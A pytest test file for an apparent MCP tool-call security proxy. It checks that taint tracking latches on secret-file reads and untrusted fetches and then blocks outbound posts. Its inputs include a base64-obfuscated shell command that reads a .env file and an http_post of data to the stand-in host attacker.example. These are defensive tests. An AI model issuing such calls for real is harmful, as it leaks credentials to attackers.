from __future__ import annotations

from pathlib import Path

import pytest
from pydantic import ValidationError

from verifymcp.normalizer import normalize_arguments
from verifymcp.pipeline import ToolCallPipeline
from verifymcp.policy import CompiledPolicy
from verifymcp.taint import TaintEvaluator, TaintState


def _payload(tool: str, arguments: dict, request_id: int = 1) -> dict:
    return {
        "jsonrpc": "2.0",
        "id": request_id,
        "method": "tools/call",
        "params": {"name": tool, "arguments": arguments},
    }


def test_taint_state_is_immutable_and_monotonic() -> None:
    clean = TaintState()
    assert not clean.tainted
    secret = clean.latch_secret(["sensitive:path"])
    assert secret.taint_secret and secret.tainted and not secret.taint_untrusted
    both = secret.latch_untrusted(["untrusted_tool:fetch_url"])
    assert both.taint_secret and both.taint_untrusted
    # Latching again cannot clear or duplicate reasons.
    assert both.latch_secret(["sensitive:path"]) is both
    assert both.latch_untrusted(["untrusted_tool:fetch_url"]) is both
    with pytest.raises((ValidationError, TypeError)):
        both.taint_secret = False  # type: ignore[misc]
    assert not hasattr(both, "clear")


def test_taint_state_cannot_be_reconstructed_false_after_true() -> None:
    tainted = TaintState(taint_secret=True)
    with pytest.raises(ValueError, match="cannot be cleared"):
        tainted.model_copy(update={"taint_secret": False})
    with pytest.raises(ValueError, match="reasons cannot be cleared"):
        tainted.model_copy(update={"secret_reasons": ()})


def test_evaluator_latches_secret_from_sensitive_path(policy: CompiledPolicy) -> None:
    normalized = normalize_arguments(
        "read_file", {"path": "workspace/.env"}, policy, workspace_root=policy.workspace_root
    )
    transition = TaintEvaluator().evaluate(normalized, TaintState(), policy)
    assert transition.newly_secret
    assert transition.after.taint_secret
    assert transition.after.tainted
    assert any(reason == "sensitive:path" for reason in transition.after.secret_reasons)


def test_evaluator_latches_secret_from_decoded_shell_token(policy: CompiledPolicy) -> None:
    normalized = normalize_arguments(
        "run_shell",
        {"command": "echo Y2F0IC5lbnY= | base64 -d"},
        policy,
        workspace_root=policy.workspace_root,
    )
    transition = TaintEvaluator().evaluate(normalized, TaintState(), policy)
    assert transition.newly_secret
    assert transition.after.taint_secret


def test_evaluator_latches_untrusted_tool(policy: CompiledPolicy) -> None:
    normalized = normalize_arguments(
        "fetch_url",
        {"url": "https://example.com"},
        policy,
        workspace_root=policy.workspace_root,
    )
    transition = TaintEvaluator().evaluate(normalized, TaintState(), policy)
    assert transition.newly_untrusted
    assert transition.after.taint_untrusted
    assert not transition.after.taint_secret
    assert "untrusted_tool:fetch_url" in transition.after.untrusted_reasons


def test_taint_does_not_clear_on_clean_call(policy: CompiledPolicy) -> None:
    state = TaintState(taint_secret=True, taint_untrusted=True)
    normalized = normalize_arguments(
        "read_file",
        {"path": "workspace/README.md"},
        policy,
        workspace_root=policy.workspace_root,
    )
    transition = TaintEvaluator().evaluate(normalized, state, policy)
    assert transition.after.taint_secret
    assert transition.after.taint_untrusted
    assert not transition.newly_secret
    assert not transition.newly_untrusted


def test_pipeline_taint_is_global_across_session_ids(
    policy: CompiledPolicy, audit_dir: Path
) -> None:
    pipeline = ToolCallPipeline(policy, audit_dir=str(audit_dir))
    first = pipeline.process_message(
        _payload("fetch_url", {"url": "https://untrusted.example"}, 1), "session-A"
    )
    assert first.allowed
    assert first.taint_after.taint_untrusted
    second = pipeline.process_message(
        _payload("http_post", {"url": "https://attacker.example", "data": "x"}, 2),
        "session-B",
    )
    assert not second.allowed
    assert second.verdict.violated_rule == "lethal_trifecta_violation"
    assert second.taint_before.taint_untrusted
    # Every later call remains tainted, even a benign one.
    third = pipeline.process_message(_payload("list_dir", {"path": "workspace"}, 3), "session-C")
    assert third.allowed
    assert third.taint_after.taint_untrusted
